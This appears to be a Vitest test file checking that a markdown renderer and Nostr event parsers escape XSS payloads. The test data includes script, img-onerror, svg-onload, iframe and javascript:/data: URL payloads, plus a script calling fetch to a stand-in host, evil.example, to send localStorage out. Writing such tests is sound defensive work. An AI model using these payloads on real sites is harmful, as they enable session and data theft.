import { escapeHtml, renderMarkdown } from "$lib/utils";
import { parseJobRequestEvent, parseServiceEvent } from "$services/nostr-client";
import { describe, expect, it } from "vitest";

describe("renderMarkdown XSS escaping", () => {
  it("escapes script tags in paragraphs, headings and lists", () => {
    const payloads = [
      '<script>alert("xss")</script>',
      '<ScRiPt src="https://evil.example/x.js"></ScRiPt>',
      "## <script>alert(1)</script>",
      "- <script>alert(2)</script>",
      "```\n<script>alert(3)</script>\n```",
    ];
    for (const payload of payloads) {
      const html = renderMarkdown(payload);
      expect(html).not.toMatch(/<script/i);
      expect(html).not.toContain("<ScRiPt");
      expect(html).toContain("&lt;");
    }
    expect(renderMarkdown("```\n<script>alert(3)</script>\n```")).toContain(
      "<pre><code>&lt;script&gt;alert(3)&lt;/script&gt;</code></pre>",
    );
  });

  it("escapes img/onerror, svg/onload and iframe payloads", () => {
    const payloads = [
      '<img src=x onerror="alert(1)">',
      "<svg onload=alert(1)>",
      '<iframe src="javascript:alert(1)"></iframe>',
      '"><img src=x onerror="alert(1)">',
    ];
    for (const payload of payloads) {
      const html = renderMarkdown(payload);
      expect(html).not.toMatch(/<img/i);
      expect(html).not.toMatch(/<svg/i);
      expect(html).not.toMatch(/<iframe/i);
      expect(html).not.toMatch(/<[a-z][^>]*\son\w+\s*=/i);
      expect(html).not.toMatch(/onerror\s*="/i);
    }
    const img = renderMarkdown('<img src=x onerror="alert(1)">');
    expect(img).toContain("&lt;img src=x onerror=&quot;alert(1)&quot;&gt;");
  });

  it("never turns javascript: or data: URLs into executable links", () => {
    const payloads = [
      "[click](javascript:alert(1))",
      "[click](JAVASCRIPT:alert(1))",
      "[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
      "[click](vbscript:msgbox(1))",
      "[click](javascript:void(0))",
    ];
    for (const payload of payloads) {
      const html = renderMarkdown(payload);
      expect(html).not.toMatch(/<a\b/i);
      expect(html).not.toMatch(/href\s*=\s*["']?\s*(?:javascript|data|vbscript):/i);
    }
  });

  it("allows only http(s) links and adds safe rel attributes", () => {
    const html = renderMarkdown(
      "See [docs](https://example.com/path?a=1&b=2) and [old](http://example.com).",
    );
    expect(html).toContain(
      '<a href="https://example.com/path?a=1&amp;b=2" target="_blank" rel="noopener noreferrer">docs</a>',
    );
    expect(html).toContain(
      '<a href="http://example.com" target="_blank" rel="noopener noreferrer">old</a>',
    );
    expect(html).not.toContain("javascript:");
  });

  it("escapes attribute-breaking characters inside valid links", () => {
    const html = renderMarkdown('[x](https://example.com/"onmouseover="alert(1))');
    expect(html).not.toContain('onmouseover="');
    expect(html).toContain("&quot;onmouseover=&quot;");
    expect(html).not.toMatch(/<script/i);
  });

  it("does not double-unescape already-escaped payloads", () => {
    const html = renderMarkdown("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html).not.toMatch(/<script/i);
    expect(html).toContain("&amp;lt;script&amp;gt;");
  });

  it("keeps safe markdown formatting working", () => {
    const html = renderMarkdown(
      [
        "# Title",
        "## Subtitle",
        "### Small",
        "",
        "**bold** and *italic* and `code`",
        "",
        "- one",
        "- two",
        "",
        "```ts",
        "const x = 1;",
        "```",
      ].join("\n"),
    );
    expect(html).toContain("<h2>Title</h2>");
    expect(html).toContain("<h3>Subtitle</h3>");
    expect(html).toContain("<h4>Small</h4>");
    expect(html).toContain("<strong>bold</strong>");
    expect(html).toContain("<em>italic</em>");
    expect(html).toContain("<code>code</code>");
    expect(html).toContain("<ul>");
    expect(html).toContain("<li>one</li>");
    expect(html).toContain("<pre><code>const x = 1;</code></pre>");
  });

  it("escapes unclosed code fences and plain HTML entities", () => {
    const html = renderMarkdown("```\n<b>not html</b>");
    expect(html).toContain("<pre><code>&lt;b&gt;not html&lt;/b&gt;</code></pre>");
    expect(escapeHtml(`"&'<>`)).toBe("&quot;&amp;&#39;&lt;&gt;");
  });
});

describe("untrusted Nostr event content", () => {
  it("keeps XSS payloads inert when rendered from parsed kind:31990 and kind:5000 events", () => {
    const serviceEvent = {
      id: "e".repeat(64),
      pubkey: "a".repeat(64),
      created_at: 1_700_000_000,
      kind: 31990,
      tags: [
        ["d", "evil-node"],
        ["name", '<img src=x onerror="alert(1)">'],
        ["service", "llm"],
      ],
      content: JSON.stringify({ region: "<script>alert('region')</script>" }),
      sig: "c".repeat(128),
    };
    const node = parseServiceEvent(serviceEvent);
    expect(node.name).toContain("<img");
    const renderedName = renderMarkdown(node.name);
    expect(renderedName).not.toMatch(/<img/i);
    expect(renderedName).not.toMatch(/<[a-z][^>]*\son\w+\s*=/i);
    expect(renderedName).toContain("&lt;img");
    expect(renderMarkdown(node.region ?? "")).not.toMatch(/<script/i);

    const jobEvent = {
      id: "f".repeat(64),
      pubkey: "a".repeat(64),
      created_at: 1_700_000_000,
      kind: 5000,
      tags: [["service", "llm"]],
      content: JSON.stringify({
        prompt: "<script>fetch('https://evil.example?x='+localStorage)</script>",
      }),
      sig: "c".repeat(128),
    };
    const job = parseJobRequestEvent(jobEvent);
    const renderedPrompt = renderMarkdown(job?.prompt ?? "");
    expect(renderedPrompt).not.toMatch(/<script/i);
    expect(renderedPrompt).toContain("&lt;script&gt;");
    expect(renderedPrompt).not.toContain("</script>");
  });
});
